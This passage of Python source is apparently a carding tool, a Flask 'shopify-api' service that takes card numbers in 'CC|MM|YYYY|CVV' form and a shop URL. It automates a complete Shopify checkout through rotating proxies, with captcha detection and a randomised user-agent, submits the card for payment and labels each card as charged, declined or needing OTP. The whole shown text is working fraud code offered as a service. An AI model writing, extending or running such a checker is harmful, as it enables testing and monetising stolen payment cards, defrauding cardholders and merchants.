                        _cooldown_site_proxy(ourl, proxy_str)
                    proxy_str = _auto_proxy(exclude_site=ourl)
                    if not proxy_str:
                        break
                    proxy = parse_proxy(proxy_str)
                    info = await fetch_products(ourl, proxy_str)
                    if not (isinstance(info, tuple) and info[0] is False):
                        break
                if isinstance(info, tuple) and info[0] is False:
                    return False, info[1], gateway, total_price, currency
            variant_id = info["variant_id"]

        connector = aiohttp.TCPConnector(ssl=False)
        timeout = aiohttp.ClientTimeout(total=30)

        async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
            cart_url = ourl + "/cart/add.js"
            checkout_endpoint = ourl + "/checkout/"

            cart_headers = {
                **headers,
                "Content-Type": "application/x-www-form-urlencoded",
                "Accept": "application/json, text/javascript",
            }
            async with session.post(
                cart_url, data=f"id={variant_id}&quantity=1", headers=cart_headers, proxy=proxy
            ) as cart_resp:
                cart_status = cart_resp.status

            if cart_status != 200:
                cart_headers_alt = {
                    **headers,
                    "Content-Type": "application/json",
                    "Accept": "application/json",
                }
                cart_data = {"items": [{"id": int(variant_id), "quantity": 1}]}
                async with session.post(
                    cart_url, json=cart_data, headers=cart_headers_alt, proxy=proxy
                ) as cart_resp_alt:
                    cart_status = cart_resp_alt.status

            if cart_status != 200:
                return False, f"Cart failed with status {cart_status}", gateway, total_price, currency

            checkout_headers = {
                **headers,
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
                "sec-fetch-dest": "document",
                "sec-fetch-mode": "navigate",
                "sec-fetch-site": "same-origin",
                "sec-fetch-user": "?1",
            }
            async with session.post(
                url=checkout_endpoint, allow_redirects=True, headers=checkout_headers, proxy=proxy
            ) as response:
                checkout_url = str(response.url)
                sst = response.headers.get("X-Checkout-One-Session-Token") or response.headers.get(
                    "x-checkout-one-session-token"
                )
                text = await response.text()

            attempt_token_match = re.search(r"/checkouts/cn/([^/?]+)", checkout_url)
            attempt_token = (
                attempt_token_match.group(1)
                if attempt_token_match
                else checkout_url.split("/")[-1].split("?")[0]
            )

            if not sst:
                sst = (
                    extract_between(text, 'name="serialized-sessionToken" content="&quot;', "&quot;")
                    or extract_between(text, 'name="serialized-sessionToken" content="', '"')
                    or extract_between(text, '"serializedSessionToken":"', '"')
                    or extract_between(text, 'data-session-token="', '"')
                    or extract_between(text, '"sessionToken":"', '"')
                )

            if "login" in checkout_url.lower():
                return False, "Site requires login!", gateway, total_price, currency

            queueToken = extract_between(text, "queueToken&quot;:&quot;", "&quot;") or extract_between(
                text, '"queueToken":"', '"'
            )
            stableId = extract_between(text, "stableId&quot;:&quot;", "&quot;") or extract_between(
                text, '"stableId":"', '"'
            )

            merch = (
                extract_between(text, "ProductVariantMerchandise/", "&quot;")
                or extract_between(text, "ProductVariantMerchandise/", "&q")
                or extract_between(text, '"merchandiseId":"gid://shopify/ProductVariantMerchandise/', '"')
                or str(variant_id)
            )

            if "currencyCode&quot;:&quot;" in text:
                currency = extract_between(text, "currencyCode&quot;:&quot;", "&quot;") or "USD"
            elif '"currencyCode":"' in text:
                currency = extract_between(text, '"currencyCode":"', '"') or "USD"

            subtotal = extract_between(
                text, "subtotalBeforeTaxesAndShipping&quot;:{&quot;value&quot;:{&quot;amount&quot;:&quot;", "&quot;"
            ) or extract_between(text, '"subtotalBeforeTaxesAndShipping":{"value":{"amount":"', '"')
            if not subtotal:
                price_match = re.search(r'"price":\s*"([\d.]+)"', text)
                subtotal = price_match.group(1) if price_match else "0.01"

            unescaped_text = text.replace("&quot;", '"').replace("&amp;", "&").replace("&#39;", "'")

            build_id = None
            build_match = re.search(r'"commitSha"\s*:\s*"([a-f0-9]{40})"', unescaped_text)
            if build_match:
                build_id = build_match.group(1)

            source_token = extract_between(text, 'name="serialized-sourceToken" content="', '"')
            if source_token:
                source_token = source_token.replace("&quot;", "").strip('"')

            ident_sig = None
            ident_match = re.search(r'checkoutCardsinkCallerIdentificationSignature":"([^"]+)"', unescaped_text)
            if ident_match:
                ident_sig = ident_match.group(1)

            if not sst:
                return False, "Failed to get session token", gateway, total_price, currency

            headers.update(
                {
                    "shopify-checkout-client": "checkout-web/1.0",
                    "shopify-checkout-source": f'id="{attempt_token}", type="cn"',
                    "x-checkout-one-session-token": sst,
                    "sec-fetch-dest": "empty",
                    "sec-fetch-mode": "cors",
                    "sec-fetch-site": "same-origin",
                }
            )
            if build_id:
                headers["x-checkout-web-build-id"] = build_id
                headers["x-checkout-web-deploy-stage"] = "production"
                headers["x-checkout-web-server-handling"] = "fast"
                headers["x-checkout-web-server-rendering"] = "yes"
            if source_token:
                headers["x-checkout-web-source-id"] = source_token

            params = {"operationName": "Proposal"}
            json_data = {
                "query": QUERY_PROPOSAL_SHIPPING,
                "variables": {
                    "sessionInput": {"sessionToken": sst},
                    "queueToken": queueToken or "",
                    "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
                    "delivery": {
                        "deliveryLines": [
                            {
                                "destination": {
                                    "partialStreetAddress": {
                                        "address1": street,
                                        "address2": address2,
                                        "city": city,
                                        "countryCode": country_code,
                                        "postalCode": s_zip,
                                        "firstName": firstName,
                                        "lastName": lastName,
                                        "zoneCode": state,
                                        "phone": phone,
                                    }
                                },
                                "selectedDeliveryStrategy": {
                                    "deliveryStrategyMatchingConditions": {
                                        "estimatedTimeInTransit": {"any": True},
                                        "shipments": {"any": True},
                                    },
                                    "options": {},
                                },
                                "targetMerchandiseLines": {"any": True},
                                "deliveryMethodTypes": ["SHIPPING"],
                                "expectedTotalPrice": {"any": True},
                                "destinationChanged": True,
                            }
                        ],
                        "noDeliveryRequired": [],
                        "useProgressiveRates": False,
                        "prefetchShippingRatesStrategy": None,
                        "supportsSplitShipping": True,
                    },
                    "merchandise": {
                        "merchandiseLines": [
                            {
                                "stableId": stableId or "1",
                                "merchandise": {
                                    "productVariantReference": {
                                        "id": f"gid://shopify/ProductVariantMerchandise/{merch}",
                                        "variantId": f"gid://shopify/ProductVariant/{variant_id}",
                                        "properties": [],
                                        "sellingPlanId": None,
                                        "sellingPlanDigest": None,
                                    }
                                },
                                "quantity": {"items": {"value": 1}},
                                "expectedTotalPrice": {"value": {"amount": subtotal, "currencyCode": currency}},
                                "lineComponentsSource": None,
                                "lineComponents": [],
                            }
                        ]
                    },
                    "payment": {
                        "totalAmount": {"any": True},
                        "paymentLines": [],
                        "billingAddress": {
                            "streetAddress": {
                                "address1": "",
                                "city": "",
                                "countryCode": country_code,
                                "lastName": "",
                                "zoneCode": state,
                                "phone": "",
                            }
                        },
                    },
                    "buyerIdentity": {
                        "customer": {"presentmentCurrency": currency, "countryCode": country_code},
                        "email": email,
                        "emailChanged": False,
                        "phoneCountryCode": country_code,
                        "marketingConsent": [{"email": {"value": email}}],
                        "shopPayOptInPhone": {"countryCode": country_code},
                        "rememberMe": False,
                    },
                    "tip": {"tipLines": []},
                    "taxes": {
                        "proposedAllocations": None,
                        "proposedTotalAmount": {"value": {"amount": "0", "currencyCode": currency}},
                        "proposedTotalIncludedAmount": None,
                        "proposedMixedStateTotalAmount": None,
                        "proposedExemptions": [],
                    },
                    "note": {"message": None, "customAttributes": []},
                    "localizationExtension": {"fields": []},
                    "nonNegotiableTerms": None,
                    "scriptFingerprint": {
                        "signature": None,
                        "signatureUuid": None,
                        "lineItemScriptChanges": [],
                        "paymentScriptChanges": [],
                        "shippingScriptChanges": [],
                    },
                    "optionalDuties": {"buyerRefusesDuties": False},
                },
                "operationName": "Proposal",
            }

            graphql_url = f"https://{urlparse(ourl).netloc}/checkouts/unstable/graphql"

            response = None
            resp_text = ""
            for i in range(2):
                response, resp_text, _ = await make_graphql_request_with_captcha_handling(
                    session, graphql_url, params, headers, json_data, checkout_url, max_retries=1, proxy=proxy
                )
                if i == 0:
                    await asyncio.sleep(1)

            if not response:
                return False, f"Request failed: {resp_text}", gateway, total_price, currency

            if is_captcha_required(resp_text):
                return False, "CAPTCHA_REQUIRED", gateway, total_price, currency

            try:
                resp_json = json.loads(resp_text)
            except json.JSONDecodeError as e:
                return False, f"Invalid JSON response: {e}", gateway, total_price, currency

            if "errors" in resp_json and resp_json["errors"]:
                errors = resp_json["errors"]
                error_msgs = [e.get("message", str(e)) for e in errors[:3]]
                return False, f"GraphQL Error: {'; '.join(error_msgs)}", gateway, total_price, currency

            try:
                data_obj = resp_json.get("data")
                if not data_obj:
                    return False, "No data in proposal response", gateway, total_price, currency
                session_data = data_obj.get("session")
                if session_data is None:
                    return False, "Session is null", gateway, total_price, currency
                negotiate = session_data.get("negotiate")
                if negotiate is None:
                    return False, "Negotiate returned null", gateway, total_price, currency
                result = negotiate.get("result")
                if result is None:
                    return False, "Result is null", gateway, total_price, currency
                result_type = result.get("__typename", "Unknown")
                if result_type == "CheckpointDenied":
                    return False, "Checkpoint Denied", gateway, total_price, currency
                if result_type == "Throttled":
                    return False, "Throttled", gateway, total_price, currency
                if result_type == "NegotiationResultFailed":
                    return False, "Negotiation failed", gateway, total_price, currency
                checkpoint_data = result.get("checkpointData")
                if result.get("queueToken"):
                    queueToken = result["queueToken"]
                seller_proposal = result.get("sellerProposal")
                if seller_proposal is None:
                    return False, "Seller proposal is null", gateway, total_price, currency
                delivery_data = seller_proposal.get("delivery")
                running_total_data = seller_proposal.get("runningTotal")
                if not running_total_data or not running_total_data.get("value"):
                    return False, "No runningTotal in sellerProposal", gateway, total_price, currency
                running_total = running_total_data["value"]["amount"]
            except (KeyError, TypeError) as e:
                return False, f"Failed to parse proposal response: {e}", gateway, total_price, currency

            if not delivery_data:
                return False, "No delivery data in proposal", gateway, total_price, currency

            delivery_type = delivery_data.get("__typename", "")
            delivery_strategy = ""
            shipping_amount = 0.0
            if delivery_type == "FilledDeliveryTerms":
                delivery_lines = delivery_data.get("deliveryLines") or []
                if delivery_lines:
                    available_strategies = delivery_lines[0].get("availableDeliveryStrategies") or []
                    if available_strategies:
                        delivery_strategy = available_strategies[0].get("handle", "")
                        shipping_amount_data = (
                            (available_strategies[0].get("amount") or {})
                            .get("value", {})
                            .get("amount", "0")
                        )
                        try:
                            shipping_amount = float(shipping_amount_data)
                        except (ValueError, TypeError):
                            shipping_amount = 0.0

            try:
                tax_data = seller_proposal.get("tax") or {}
                if tax_data.get("__typename") == "FilledTaxTerms":
                    tax_amount_data = (tax_data.get("totalTaxAmount") or {}).get("value", {}).get("amount", "0")
                    tax_amount = float(tax_amount_data)
                else:
                    tax_amount = 0.0
            except (ValueError, TypeError):
                tax_amount = 0.0

            payment_data = seller_proposal.get("payment") or {}
            if payment_data.get("__typename") == "FilledPaymentTerms":
                payment_methods = payment_data.get("availablePaymentLines") or []
                for method in payment_methods:
                    pm = method.get("paymentMethod") or {}
                    pid = pm.get("paymentMethodIdentifier")
                    pname = (pm.get("extensibilityDisplayName") or pm.get("name", "")).lower()
                    if not pid and not pm.get("name"):
                        continue
                    if "shopify" in pname or pid:
                        payment_identifier = pid
                        gateway = pm.get("extensibilityDisplayName") or pm.get("name", "UNKNOWN")
                        total_price = f"{float(running_total) + shipping_amount + tax_amount:.2f}"
                        if "shopify" in pname:
                            break

            if not payment_identifier:
                return False, "No valid payment method found", gateway, total_price, currency

            json_data["query"] = QUERY_PROPOSAL_DELIVERY
            json_data["variables"]["queueToken"] = queueToken or ""
            json_data["variables"]["delivery"]["deliveryLines"][0]["selectedDeliveryStrategy"] = {
                "deliveryStrategyByHandle": {
                    "handle": delivery_strategy,
                    "customDeliveryRate": False,
                },
                "options": {},
            }
            json_data["variables"]["delivery"]["deliveryLines"][0]["targetMerchandiseLines"] = {
                "lines": [{"stableId": stableId or "1"}]
            }
            json_data["variables"]["delivery"]["deliveryLines"][0]["expectedTotalPrice"] = {
                "value": {"amount": str(shipping_amount), "currencyCode": currency}
            }
            json_data["variables"]["delivery"]["deliveryLines"][0]["destinationChanged"] = False
            json_data["variables"]["payment"]["billingAddress"] = {
                "streetAddress": {
                    "address1": street,
                    "address2": address2,
                    "city": city,
                    "countryCode": country_code,
                    "postalCode": s_zip,
                    "firstName": firstName,
                    "lastName": lastName,
                    "zoneCode": state,
                    "phone": phone,
                }
            }
            json_data["variables"]["taxes"]["proposedTotalAmount"]["value"]["amount"] = str(tax_amount)
            json_data["variables"]["buyerIdentity"]["shopPayOptInPhone"]["number"] = phone

            response, resp_text, _ = await make_graphql_request_with_captcha_handling(
                session, graphql_url, params, headers, json_data, checkout_url, max_retries=1, proxy=proxy
            )
            if is_captcha_required(resp_text):
                return False, "CAPTCHA_REQUIRED on delivery proposal", gateway, total_price, currency

            payload = {
                "credit_card": {
                    "number": cc,
                    "month": int(mes),
                    "year": int(ano),
                    "verification_value": cvv,
                    "start_month": None,
                    "start_year": None,
                    "issue_number": "",
                    "name": f"{firstName} {lastName}",
                },
                "payment_session_scope": urlparse(ourl).netloc,
            }
            vault_headers = {
                "Content-Type": "application/json",
                "Accept": "application/json",
                "Accept-Language": "en-US,en;q=0.9",
                "Origin": "https://checkout.pci.shopifyinc.com",
                "Referer": "https://checkout.pci.shopifyinc.com/build/a8e4a94/number-ltr.html?identifier=&locationURL=",
                "User-Agent": _rand_ua(),
                "sec-ch-ua": '"Chromium";v="130", "Not-A.Brand";v="24", "Microsoft Edge";v="130"',
                "sec-ch-ua-mobile": "?0",
                "sec-ch-ua-platform": '"Windows"',
                "sec-fetch-dest": "empty",
                "sec-fetch-mode": "cors",
                "sec-fetch-site": "same-origin",
                "sec-fetch-storage-access": "active",
            }
            if ident_sig:
                vault_headers["shopify-identification-signature"] = ident_sig

            token = None
            for vault_retry in range(3):
                try:
                    async with session.post(
                        "https://checkout.pci.shopifyinc.com/sessions",
                        json=payload,
                        headers=vault_headers,
                        proxy=proxy,
                    ) as v_resp:
                        token_data = await v_resp.json(content_type=None)
                        token = token_data.get("id")
                        if token:
                            break
                except Exception:
                    pass
                if vault_retry < 2:
                    new_proxy = _auto_proxy(exclude_site=ourl)
                    if new_proxy:
                        proxy = parse_proxy(new_proxy)
                    await asyncio.sleep(0.5)

            if not token:
                return False, "Unable to get payment token", gateway, total_price, currency

            params = {"operationName": "SubmitForCompletion"}
            submit_variables = {
                "input": {
                    "sessionInput": {"sessionToken": sst},
                    "queueToken": queueToken or "",
                    "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
                    "delivery": {
                        "deliveryLines": [
                            {
                                "destination": {
                                    "streetAddress": {
                                        "address1": street,
                                        "address2": address2,
                                        "city": city,
                                        "countryCode": country_code,
                                        "postalCode": s_zip,
                                        "firstName": firstName,
                                        "lastName": lastName,
                                        "zoneCode": state,
                                        "phone": phone,
                                    }
                                },
                                "selectedDeliveryStrategy": {
                                    "deliveryStrategyByHandle": {
                                        "handle": delivery_strategy,
                                        "customDeliveryRate": False,
                                    },
                                    "options": {"phone": phone},
                                },
                                "targetMerchandiseLines": {"lines": [{"stableId": stableId or "1"}]},
                                "deliveryMethodTypes": ["SHIPPING"],
                                "expectedTotalPrice": {
                                    "value": {"amount": str(shipping_amount), "currencyCode": currency}
                                },
                                "destinationChanged": False,
                            }
                        ],
                        "noDeliveryRequired": [],
                        "useProgressiveRates": True,
                        "prefetchShippingRatesStrategy": None,
                        "supportsSplitShipping": True,
                    },
                    "merchandise": {
                        "merchandiseLines": [
                            {
                                "stableId": stableId or "1",
                                "merchandise": {
                                    "productVariantReference": {
                                        "id": f"gid://shopify/ProductVariantMerchandise/{merch}",
                                        "variantId": f"gid://shopify/ProductVariant/{variant_id}",
                                        "properties": [],
                                        "sellingPlanId": None,
                                        "sellingPlanDigest": None,
                                    }
                                },
                                "quantity": {"items": {"value": 1}},
                                "expectedTotalPrice": {"value": {"amount": subtotal, "currencyCode": currency}},
                                "lineComponentsSource": None,
                                "lineComponents": [],
                            }
                        ]
                    },
                    "payment": {
                        "totalAmount": {"any": True},
                        "paymentLines": [
                            {
                                "paymentMethod": {
                                    "directPaymentMethod": {
                                        "paymentMethodIdentifier": payment_identifier,
                                        "sessionId": token,
                                        "billingAddress": {
                                            "streetAddress": {
                                                "address1": street,
                                                "address2": address2,
                                                "city": city,
                                                "countryCode": country_code,
                                                "postalCode": s_zip,
                                                "firstName": firstName,
                                                "lastName": lastName,
                                                "zoneCode": state,
                                                "phone": phone,
                                            }
                                        },
                                        "cardSource": None,
                                    }
                                },
                                "amount": {"value": {"amount": total_price, "currencyCode": currency}},
                                "dueAt": None,
                            }
                        ],
                        "billingAddress": {
                            "streetAddress": {
                                "address1": street,
                                "address2": address2,
                                "city": city,
                                "countryCode": country_code,
                                "postalCode": s_zip,
                                "firstName": firstName,
                                "lastName": lastName,
                                "zoneCode": state,
                                "phone": phone,
                            }
                        },
                    },
                    "buyerIdentity": {
                        "customer": {"presentmentCurrency": currency, "countryCode": country_code},
                        "email": email,
                        "emailChanged": False,
                        "phoneCountryCode": country_code,
                        "marketingConsent": [{"email": {"value": email}}],
                        "shopPayOptInPhone": {"number": phone, "countryCode": country_code},
                        "rememberMe": False,
                    },
                    "taxes": {
                        "proposedAllocations": None,
                        "proposedTotalAmount": {"value": {"amount": str(tax_amount), "currencyCode": currency}},
                        "proposedTotalIncludedAmount": None,
                        "proposedMixedStateTotalAmount": None,
                        "proposedExemptions": [],
                    },
                    "tip": {"tipLines": []},
                    "note": {"message": None, "customAttributes": []},
                    "localizationExtension": {"fields": []},
                    "nonNegotiableTerms": None,
                    "optionalDuties": {"buyerRefusesDuties": False},
                },
                "attemptToken": attempt_token,
                "metafields": [],
                "analytics": {"requestUrl": checkout_url},
            }
            if checkpoint_data:
                submit_variables["input"]["checkpointData"] = checkpoint_data

            submit_json_data = {
                "query": MUTATION_SUBMIT,
                "variables": submit_variables,
                "operationName": "SubmitForCompletion",
            }

            response, text, _ = await make_graphql_request_with_captcha_handling(
                session, graphql_url, params, headers, submit_json_data, checkout_url, max_retries=1, proxy=proxy
            )
            if is_captcha_required(text):
                return False, "CAPTCHA_REQUIRED on submit", gateway, total_price, currency
            if "Your order total has changed." in text:
                return False, "Site not supported", gateway, total_price, currency
            if "The requested payment method is not available." in text:
                return False, "Payment method not available", gateway, total_price, currency

            try:
                resp_json = json.loads(text)
                submit_data = (resp_json.get("data") or {}).get("submitForCompletion") or {}
                if not submit_data:
                    errors = resp_json.get("errors") or []
                    for error in errors:
                        code = error.get("code")
                        if code:
                            return False, code, gateway, total_price, currency
                    return False, "Empty submit response", gateway, total_price, currency

                result_type = submit_data.get("__typename", "")
                if result_type in ("SubmitSuccess", "SubmittedForCompletion", "SubmitAlreadyAccepted"):
                    receipt = submit_data.get("receipt") or {}
                    if receipt:
                        if receipt.get("__typename") == "ProcessedReceipt":
                            return True, "ORDER_PLACED", gateway, total_price, currency
                        rid = receipt.get("id")
                    else:
                        return False, "SubmitSuccess but no receipt", gateway, total_price, currency
                elif result_type == "SubmitFailed":
                    reason = submit_data.get("reason", "Unknown reason")
                    return False, extract_clean_response(reason), gateway, total_price, currency
                elif result_type == "SubmitRejected":
                    errors = submit_data.get("errors") or []
                    for error in errors:
                        code = error.get("code", "")
                        localized_msg = error.get("localizedMessage", "")
                        non_localized_msg = error.get("nonLocalizedMessage", "")
                        if code in ("GENERIC_ERROR", "PAYMENT_FAILED", ""):
                            detail = localized_msg or non_localized_msg
                            if detail:
                                return False, detail, gateway, total_price, currency
                        if code:
                            return False, code, gateway, total_price, currency
                    return False, "Submit Rejected", gateway, total_price, currency
                elif result_type == "Throttled":
                    return False, "Throttled", gateway, total_price, currency
                else:
                    receipt = submit_data.get("receipt") or {}
                    if not receipt:
                        return False, "No receipt in submit response", gateway, total_price, currency
                    rid = receipt.get("id")

                if not rid:
                    return False, "No receipt ID", gateway, total_price, currency
            except json.JSONDecodeError:
                return False, f"Invalid JSON in submit response: {text[:100]}", gateway, total_price, currency
            except Exception as e:
                return False, f"Error parsing submit: {e}", gateway, total_price, currency

            params = {"operationName": "PollForReceipt"}
            poll_json_data = {
                "query": QUERY_POLL,
                "variables": {"receiptId": rid, "sessionToken": sst},
                "operationName": "PollForReceipt",
            }
            await asyncio.sleep(1)
            final_text = ""
            for _ in range(4):
                response, final_text, _ = await make_graphql_request_with_captcha_handling(
                    session, graphql_url, params, headers, poll_json_data, checkout_url, max_retries=1, proxy=proxy
                )
                if is_captcha_required(final_text):
                    return True, "CARD_DECLINED", gateway, total_price, currency
                try:
                    poll_json = json.loads(final_text)
                    receipt_data = (poll_json.get("data") or {}).get("receipt") or {}
                    if receipt_data:
                        typename = receipt_data.get("__typename", "")
                        if typename == "ProcessedReceipt":
                            return True, "ORDER_PLACED", gateway, total_price, currency
                        if typename == "FailedReceipt":
                            error = receipt_data.get("processingError") or {}
                            error_type = error.get("__typename", "")
                            if error_type == "PaymentFailed":
                                code = error.get("code", "")
                                msg = error.get("messageUntranslated", "")
                                if code in ("GENERIC_ERROR", "PAYMENT_FAILED", "") and msg:
                                    return True, msg, gateway, total_price, currency
                                return True, code if code else "PAYMENT_FAILED", gateway, total_price, currency
                            code = error.get("code") or error_type or "UNKNOWN_ERROR"
                            return True, code, gateway, total_price, currency
                        if typename == "ActionRequiredReceipt":
                            return True, "OTP_REQUIRED", gateway, total_price, currency
                        if typename in ("ProcessingReceipt", "WaitingReceipt"):
                            await asyncio.sleep(4)
                            continue
                except Exception:
                    pass
                if "WaitingReceipt" in final_text:
                    await asyncio.sleep(4)
                else:
                    break

            if "CAPTCHA_REQUIRED" in final_text:
                return True, "CARD_DECLINED", gateway, total_price, currency
            if "WaitingReceipt" in final_text:
                return False, "Change Proxy or Site", gateway, total_price, currency

            try:
                res_json = json.loads(final_text)
                result_code = (
                    ((res_json.get("data") or {}).get("receipt") or {})
                    .get("processingError", {})
                    .get("code")
                )
                if "shopify_payments" in str(res_json):
                    return True, "ORDER_PLACED", gateway, total_price, currency
                if result_code:
                    return True, result_code, gateway, total_price, currency
                return True, "MISMATCHED_BILL", gateway, total_price, currency
            except Exception:
                pass

            code = extract_between(final_text, '{"code":"', '"')
            final_lower = final_text.lower()
            if "actionreq" in final_lower or "action_required" in final_lower:
                return True, "OTP_REQUIRED", gateway, total_price, currency
            if "processedreceipt" in final_lower:
                return True, "ORDER_PLACED", gateway, total_price, currency
            if "failedreceipt" in final_lower or "declined" in final_lower:
                return True, code if code else "CARD_DECLINED", gateway, total_price, currency
            return False, "Unknown Result", gateway, total_price, currency

    except Exception as e:
        return False, f"Error Processing Card: {e}", gateway, total_price, currency


def parse_cc_string(cc_string):
    parts = cc_string.split("|")
    if len(parts) != 4:
        raise ValueError("Invalid CC format. Use: CC|MM|YYYY|CVV")
    cc = parts[0].strip()
    mes = parts[1].strip()
    ano = parts[2].strip()
    cvv = parts[3].strip()
    if len(ano) == 2:
        ano = "20" + ano
    if not (cc.isdigit() and mes.isdigit() and ano.isdigit() and cvv.isdigit()):
        raise ValueError("Invalid CC numeric fields")
    return {"cc": cc, "mes": mes, "ano": ano, "cvv": cvv}


async def process_card_async(cc, mes, ano, cvv, site_url, variant_id=None, proxy_str=None):
    return await process_card(cc, mes, ano, cvv, site_url, variant_id, proxy_str)


app = Flask(__name__)


@app.route("/", methods=["GET"])
def health_check():
    return jsonify({
        "status": True,
        "service": "shopify-api",
        "endpoints": {
            "check": "/shopify?site=example.com&cc=4111111111111111|12|2028|123"
        }
    }), 200


@app.route("/shopify", methods=["GET", "POST"])
def shopify_checker():
    try:
        payload_data = request.get_json(silent=True) or {}
        site = request.args.get("site") or request.form.get("site") or payload_data.get("site")
        cc_string = request.args.get("cc") or request.form.get("cc") or payload_data.get("cc")
        proxy_str = request.args.get("proxy") or request.form.get("proxy") or payload_data.get("proxy")
        variant_id = request.args.get("variant") or request.form.get("variant") or payload_data.get("variant")

        if not proxy_str:
            proxy_str = _auto_proxy()
        elif proxy_str:
            with _PROXY_LOCK:
                _last_used[proxy_str] = time.time()

        if not site:
            return jsonify({"error": "Missing 'site' parameter", "status": False}), 400

        if not cc_string:
            return jsonify({"error": "Missing 'cc' parameter in format CC|MM|YYYY|CVV", "status": False}), 400

        try:
            cc_parts = parse_cc_string(cc_string)
            cc = cc_parts["cc"]
            mes = cc_parts["mes"]
            ano = cc_parts["ano"]
            cvv = cc_parts["cvv"]
        except ValueError as e:
            return jsonify({"error": str(e), "status": False}), 400

        success, message, gateway, price, currency = asyncio.run(
            process_card_async(cc, mes, ano, cvv, site, variant_id, proxy_str)
        )
        if not success and "429" in str(message) and proxy_str:
            _cooldown_site_proxy(site, proxy_str)
        for _ in range(5):
            if not success and "429" in str(message):
                _cooldown_proxy(proxy_str)
                proxy_str = _auto_proxy(exclude_site=site)
                if not proxy_str:
                    break
                success, message, gateway, price, currency = asyncio.run(
                    process_card_async(cc, mes, ano, cvv, site, variant_id, proxy_str)
                )
                if success or "429" not in str(message):
                    break
            else:
                break

        if not success and proxy_str:
            msg_lower = str(message).lower()
            if any(
                x in msg_lower
                for x in ("proxy", "407", "connection refused", "connection reset", "cannot connect", "timeout")
            ):
                _mark_proxy_fail(proxy_str)

        clean_response = extract_clean_response(message)
        try:
            numeric_price = float(price)
        except (ValueError, TypeError):
            numeric_price = 0.0

        return jsonify(
            {
                "Gateway": gateway,
                "Price": numeric_price,
                "Response": clean_response,
                "Status": success,
                "cc": cc_string,
            }
        )

    except Exception as e:
        return (
            jsonify(
                {
                    "error": str(e),
                    "status": False,
                    "Gateway": "UNKNOWN",
                    "Price": 0.0,
                    "Response": f"ERROR: {e}",
                    "cc": request.args.get("cc", ""),
                }
            ),
            500,
        )


if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--port", type=int, default=PORT)
    args = parser.parse_args()
    print(f"API Server running on port {args.port}")
    app.run(host="0.0.0.0", port=args.port, debug=False, threaded=True)
